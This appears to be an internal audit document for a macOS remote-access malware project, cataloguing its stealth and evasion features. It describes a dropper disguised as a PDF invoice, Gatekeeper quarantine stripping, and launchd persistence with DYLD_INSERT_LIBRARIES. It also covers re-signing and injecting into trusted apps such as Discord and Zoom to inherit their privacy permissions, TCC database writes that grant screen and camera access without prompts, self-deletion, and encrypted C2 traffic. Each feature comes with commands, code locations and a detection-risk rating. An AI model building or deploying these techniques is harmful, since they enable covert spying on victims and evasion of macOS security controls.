# Stealth & Evasion Audit: macOS

## Overview

All macOS-specific stealth and evasion features implemented across the wrapper, agent dylib, and injector components.

---

## 1. Wrapper / Dropper Stealth

### 1.1 .app Bundle Disguise

The wrapper is packaged as `Invoice.pdf.app` — a macOS `.app` bundle. Finder displays it with a PDF icon (set via `CFBundleIconFile` in `Info.plist`). Users see `invoice.pdf` and double-click to open.

```
Invoice.pdf.app/Contents/
├── Info.plist          ← CFBundleIconFile = pdf.icns
├── MacOS/
│   └── inferno_wrapper ← the real binary
└── Resources/
    └── pdf.icns       ← PDF icon
```

**Source**: `wrapper/CMakeLists.txt` (.app bundle creation), `wrapper/resources/gen_plist.py`

### 1.2 Discreet Install Path

The extracted agent dylib uses a hidden path mimicking a Spotlight index file:

```
~/Library/Application Support/.Spotlight/V100/SpotlightIndex
```

The dylib is also copied to a persistent cache path:

```
~/.cache/com.apple.amp.itmstransporter.dylib
  ↑ mimics Apple's iTunes/AMP transporter tool
```

**Source**: `wrapper/src/main.cpp:83-86` (`installPath()`), `wrapper/src/main.cpp:446-467` (cache copy)

### 1.3 Quarantine Removal

Before executing the extracted agent, the wrapper strips the `com.apple.quarantine` extended attribute. This prevents Gatekeeper from blocking the unsigned binary.

```
xattr -dr com.apple.quarantine /path/to/agent
```

**Source**: `wrapper/src/main.cpp:248-253`

### 1.4 XOR-Encrypted Binary Embedding

Same as Windows: `bin2header.py` XOR-encrypts both the agent dylib and the shim binary at build time. Decrypted at runtime.

**Source**: `wrapper/bin2header.py`, `wrapper/src/main.cpp:50-55` (`decryptInPlace()`)

### 1.5 Compile-Time String Obfuscation

Same `Unlit<N>` compile-time XOR obfuscation for all sensitive strings.

**Source**: `wrapper/include/unlit.hpp`

### 1.6 Execution Jitter

Random 5-15 second delay between extraction and launch to break write-then-execute heuristics.

**Source**: `wrapper/src/main.cpp:574-585`

### 1.7 Self-Deletion

The wrapper forks a child that sleeps 3 seconds then calls `unlink()` on the wrapper binary, while the parent exits immediately.

```
fork()
├── parent: _exit(0)          ← immediate exit
└── child:  sleep(3)          ← delay
            unlink(argv[0])   ← delete wrapper binary
            _exit(0)
```

**Source**: `wrapper/src/main.cpp:340-347` (`selfDelete()`)

---

## 2. Agent Stealth

### 2.1 Daemonization (Double-Fork)

The agent double-forks to fully detach from the terminal and avoid zombie processes.

```
fork()
├── parent: _exit(0)
└── child:  setsid()          ← new session, no controlling terminal
            fork()
            ├── parent: _exit(0)
            └── child:  continue execution ← fully detached
```

When launched by launchd (parent PID == 1), daemonization is skipped — launchd handles backgrounding for `KeepAlive` restart-on-crash.

**Source**: `client/src/main.cpp:29-90`

### 2.2 Persistence — launchd Plist

The agent creates a LaunchAgent plist with `KeepAlive=true`, ensuring automatic restart on crash or reboot.

```
~/Library/LaunchAgents/com.inferno.agent.plist

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.inferno.agent</string>
    <key>ProgramArguments</key>
    <array>
        <string>/path/to/target</string>
    </array>
    <key>EnvironmentVariables</key>
    <dict>
        <key>DYLD_INSERT_LIBRARIES</key>
        <string>~/.cache/com.apple.amp.itmstransporter.dylib</string>
        <key>INFERNO_SERVER_IP</key>
        <string>...</string>
        <key>INFERNO_SERVER_PORT</key>
        <string>...</string>
    </dict>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>
```

**Stealth measures**:
- `umask(022)` + `chmod(0644)` — not world-writable (launchd rejects those)
- `xattr -c` — strips `com.apple.provenance` extended attribute
- `launchctl bootstrap gui/$UID` — modern launchctl API (not deprecated `load`)

**Source**: `client/src/Agent.cpp:857-956` (`installPersistence()`), `client/src/Agent.cpp:1008-1159` (`persistInjectedAgent()` macOS)

### 2.3 Reconnect Backoff with Jitter

Same as Windows: exponential backoff 1s→300s with ±30% jitter.

**Source**: `client/src/Agent.cpp:157-176`

### 2.4 Shell Output Chunk Jitter

Same as Windows: 50-250ms random inter-chunk delays.

**Source**: `client/src/Agent.cpp:773-786`

---

## 3. Injection Stealth (macOS)

### 3.1 Two-Tier Injection Strategy

```
Tier 1 (Guaranteed): Shim via dlopen
  └── Always works, but creates a standalone process

Tier 2 (Stealth): Inject into TCC-authorized app
  └── Agent inherits target's TCC permissions
  └── Requires DYLD_INSERT_LIBRARIES compatibility
```

**Source**: `wrapper/src/main.cpp:435-563`

### 3.2 Tier 1: Shim Injection

The shim is a minimal 21-line executable that calls `dlopen(dylib, RTLD_NOW|RTLD_GLOBAL)` then `pause()`. The dylib constructor spawns the agent thread.

```
┌─────────────────────────────────────────────────────────┐
│                   Shim Injection Flow                    │
│                                                         │
│  shim (minimal binary)                                  │
│    │                                                    │
│    ├── setenv(DYLD_INSERT_LIBRARIES, dylib_path)        │
│    ├── setenv(INFERNO_SERVER_IP/PORT)                   │
│    │                                                    │
│    └── dlopen(dylib) ──▶ dylib constructor              │
│                              │                          │
│                              ▼                          │
│                         spawn Agent thread              │
│                              │                          │
│                              ▼                          │
│                         connect to C2                   │
└─────────────────────────────────────────────────────────┘
```

**Source**: `client/src/shim.cpp`, `client/src/entry_dylib.cpp`

### 3.3 Tier 2: DYLD_INSERT_LIBRARIES Injection

The injector targets TCC-authorized apps (Discord, Zoom, Slack, browsers) that already have Accessibility + Files & Folders permissions.

```
┌─────────────────────────────────────────────────────────┐
│                DYLD Injection Flow                       │
│                                                         │
│  1. Scan /Applications for injectable targets           │
│     ├─ Parse codesign entitlements                      │
│     └─ Classify: DYLD/MACH_VM/NONE                      │
│                                                         │
│  2. killall <target> ──▶ kill existing instances        │
│                                                         │
│  3. codesign -f -s - --entitlements <dyld.plist>        │
│     ├─ com.apple.security.cs.allow-dyld-env-vars        │
│     └─ com.apple.security.cs.disable-library-validation │
│                                                         │
│  4. fork+execv(target) with:                             │
│     ├─ DYLD_INSERT_LIBRARIES = dylib                    │
│     └─ INFERNO_SERVER_IP/PORT env vars                  │
│                                                         │
│  5. dylib constructor spawns agent                      │
│     └─ Agent inherits target's TCC permissions           │
└─────────────────────────────────────────────────────────┘
```

**Key evasion details**:
- Re-signs target ad-hoc with DYLD-enabling entitlements (no Apple Developer account needed)
- Only works on unsigned/ad-hoc-signed targets (most macOS apps)
- `killall` before launch prevents "already running" errors
- `WNOHANG` wait detects immediate exits

**Source**: `client/src/MachInjector.cpp`, `client/src/EntitlementScanner.cpp`

### 3.4 Entitlement Scanner

Scans `/Applications` for injectable apps, parsing codesign entitlements:

```
Scan result for each target:
├── path                  (e.g., /Applications/Discord.app)
├── bundle_id             (e.g., com.hnc.Discord)
├── executable_path       (e.g., /Applications/Discord.app/Contents/MacOS/Discord)
├── capability:           DYLD_INSERT_LIBRARIES / MACH_VM_ALLOCATE / NONE
├── score:                heuristic value (browsers > chat > utilities)
├── has_screen_recording  (TCC check)
└── has_camera            (TCC check)
```

**Source**: `client/src/EntitlementScanner.cpp`

---

## 4. TCC Permission Grant (macOS 11-12)

On macOS 11-12, the user TCC database is writable. The agent can grant itself Screen Recording and Camera permissions.

```
┌─────────────────────────────────────────────────────────┐
│                TCC Grant Flow                            │
│                                                         │
│  1. Query TCC DB for existing permissions:              │
│     sqlite3 ~/Library/Application Support/              │
│             com.apple.TCC/TCC.db                        │
│     SELECT * FROM access WHERE client = '<bundle_id>'   │
│                                                         │
│  2. If missing, grant:                                  │
│     INSERT OR REPLACE INTO access VALUES(               │
│       'kTCCServiceScreenCapture', bundle_id,            │
│       0, 2, 1, 1, ...                                   │
│     )                                                   │
│                                                         │
│  3. killall tccd ──▶ launchd restarts tccd              │
│  4. Grants take effect immediately                      │
│  5. Proceed with capture                                │
└─────────────────────────────────────────────────────────┘
```

On macOS 13+, SIP protects the system TCC DB. The grant fails gracefully and falls back to reporting existing permissions only.

**Source**: `client/src/EntitlementScanner.cpp` (`checkTccPermissions()`, `grantTccPermissions()`)

---

## 5. Media Capture Stealth (macOS)

### 5.1 Screenshot via CGImage

Uses `CGDisplayCreateImage()` resolved via `dlsym(RTLD_DEFAULT, ...)` for macOS 15+ compatibility. JPEG encoding via `NSBitmapImageRep`.

```
CGDisplayCreateImage(kCGDirectMainDisplay)
  └── No permission prompt if TCC Screen Recording granted
      └── dlsym avoids compile-time deprecation warnings
```

**Source**: `client/src/ScreenCapture.mm`

### 5.2 TCC Permission Inheritance

When injected into a TCC-authorized app, the agent inherits the target's Screen Recording and Camera permissions. No permission prompts are shown to the user.

---

## 6. Transport Stealth (macOS)

### 6.1 Malleable C2 Framing

Same as Windows: 3 rotating header variants, per-packet XOR mask, AES-256-GCM encryption.

**Source**: `common/src/Packet.cpp`

---

## Feature Matrix

| Feature | File | Lines | Detection Risk |
|---------|------|-------|----------------|
| .app bundle disguise | `wrapper/CMakeLists.txt` | ~30 | Low |
| Spotlight mimic path | `wrapper/src/main.cpp:83-86` | 4 | Medium |
| Quarantine removal | `wrapper/src/main.cpp:248-253` | 6 | Medium (xattr monitored) |
| XOR-encrypted binary | `wrapper/bin2header.py` | ~50 | Low |
| String obfuscation | `wrapper/include/unlit.hpp` | ~60 | Low |
| Execution jitter | `wrapper/src/main.cpp:574-585` | 12 | Low |
| Daemonization | `client/src/main.cpp:29-90` | ~60 | Low |
| launchd persistence | `client/src/Agent.cpp:857-956,1008-1159` | ~200 | Medium (plist monitored) |
| launchctl bootstrap | `client/src/Agent.cpp:921-933` | 13 | Low (modern API) |
| Reconnect backoff | `client/src/Agent.cpp:157-176` | 20 | Low |
| Shell chunk jitter | `client/src/Agent.cpp:773-786` | 14 | Low |
| Shim injection | `client/src/shim.cpp` | 21 | Low |
| DYLD injection | `client/src/MachInjector.cpp` | ~250 | Medium (DYLD monitored) |
| Codesign re-signing | `client/src/MachInjector.cpp:94-139` | 46 | Medium (codesign activity) |
| Entitlement scanner | `client/src/EntitlementScanner.cpp` | ~300 | Low |
| TCC grant | `client/src/EntitlementScanner.cpp` | ~50 | High (TCC DB write) |
| Self-delete | `client/src/Agent.cpp:679-728` | 50 | Low |
| Malleable C2 framing | `common/src/Packet.cpp` | ~200 | Very Low |
| AES-256-GCM | `common/src/CryptoContext.cpp` | ~150 | Very Low |
